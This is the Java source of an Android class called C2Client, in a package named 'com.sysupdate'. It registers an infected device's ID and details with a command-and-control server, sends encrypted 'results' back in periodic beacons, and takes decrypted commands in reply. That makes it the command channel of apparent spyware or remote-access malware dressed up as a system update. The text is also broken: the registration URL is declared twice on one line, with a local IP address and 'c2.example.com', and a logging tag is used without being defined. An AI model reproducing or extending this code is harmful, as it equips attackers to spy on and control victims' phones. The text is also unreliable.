package com.sysupdate;

import android.util.Log;
import org.json.JSONObject;
import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;

public class C2Client {
    private static final String C2_URL = "http://192.168.1.6:8080/api/v1/beacon";
    private static final String REG_URL = "http://192.168.1.6:8080/api/v1/register";    private static final String REG_URL = "https://c2.example.com/api/v1/register";
    private static String post(String url, String body) throws Exception {
        HttpURLConnection c = (HttpURLConnection) new URL(url).openConnection();
        c.setRequestMethod("POST");
        c.setDoOutput(true);
        c.setConnectTimeout(15000);
        c.setReadTimeout(30000);
        c.setRequestProperty("Content-Type", "text/plain; charset=utf-8");
        try (OutputStream os = c.getOutputStream()) {
            os.write(body.getBytes("UTF-8"));
        }
        int code = c.getResponseCode();
        if (code != 200) throw new RuntimeException("HTTP " + code);
        StringBuilder sb = new StringBuilder();
        try (BufferedReader br = new BufferedReader(new InputStreamReader(c.getInputStream()))) {
            String l;
            while ((l = br.readLine()) != null) sb.append(l);
        }
        return sb.toString();
    }

    public static boolean register(String id, JSONObject info) {
        try {
            JSONObject p = new JSONObject();
            p.put("id", id);
            p.put("info", info);
            post(REG_URL, Crypto.encrypt(p.toString().getBytes("UTF-8")));
            return true;
        } catch (Exception e) {
            Log.e(TAG, "register: " + e.getMessage());
            return false;
        }
    }

    public static JSONObject beacon(String id, JSONObject results) {
        try {
            JSONObject p = new JSONObject();
            p.put("id", id);
            if (results != null) p.put("results", results);
            String resp = post(C2_URL, Crypto.encrypt(p.toString().getBytes("UTF-8")));
            return new JSONObject(new String(Crypto.decrypt(resp), "UTF-8"));
        } catch (Exception e) {
            Log.e(TAG, "beacon: " + e.getMessage());
            return null;
        }
    }
}
